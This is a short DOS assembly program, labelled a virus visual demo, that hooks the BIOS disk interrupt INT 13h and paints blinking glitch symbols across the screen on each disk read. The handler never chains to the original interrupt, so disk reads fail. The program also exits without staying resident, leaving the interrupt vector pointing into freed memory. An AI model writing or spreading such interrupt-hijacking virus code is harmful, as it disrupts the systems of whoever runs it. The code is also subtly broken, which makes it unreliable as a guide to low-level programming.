;bit16                         ; 16-bit COM program
org 0x100                      ; COM entry point

jmp short start
nop
bsOEM  db "SalmaV05"           ; your own signature

start:
    push ax
    push es

    cli
    xor ax, ax
    mov es, ax                 ; ES = 0000 for IVT access

    ; Hook INT 13h in IVT
    mov word [es:0x13*4], _my_int
    mov word [es:0x13*4+2], cs

    sti

    pop es
    pop ax

    ; Exit back to DOS after installing hook
    mov ah, 0x4C
    xor al, al
    int 21h

; -------------------------------------------------
; Custom INT 13h handler
; -------------------------------------------------
_my_int:
    pusha

    ; Only trigger on BIOS disk read: INT 13h, AH=02h
    cmp ah, 0x02
    je  _my_virus_demo
    jmp _my_int_end

; -------------------------------------------------
; Virus visual effect
; Dramatic glitch storm across the screen
; -------------------------------------------------
_my_virus_demo:
    mov ax, 0B800h
    mov es, ax
    xor di, di

    mov cx, 320                ; number of glitch marks
    mov bx, 11                 ; jump distance seed
    mov dl, 1Eh                ; starting color: yellow on blue

draw_loop:
    ; pick one of several CP437 symbols for a corrupted look
    mov al, bl
    and al, 03h
    cmp al, 0
    je  sym_block
    cmp al, 1
    je  sym_star
    cmp al, 2
    je  sym_plus
    jmp sym_light

sym_block:
    mov byte [es:di], 219      ; █
    jmp put_attr

sym_star:
    mov byte [es:di], '*'
    jmp put_attr

sym_plus:
    mov byte [es:di], '+'
    jmp put_attr

sym_light:
    mov byte [es:di], 176      ; light shade ░

put_attr:
    inc di
    mov byte [es:di], dl       ; color attribute
    inc di

    ; change color each time for chaos
    add dl, 7
    or  dl, 80h                ; blinking bit on

    ; jump around screen in a strange pattern
    add di, bx
    add bx, 17
    and bx, 007Fh
    add bx, 5

    ; wrap inside screen memory (80*25*2 = 4000 bytes)
    cmp di, 3998
    jb  keep_going
    sub di, 3998

keep_going:
    loop draw_loop

_my_int_end:
    popa
    iret                        ; must return from interrupt

padding times 256-($-$$) db 0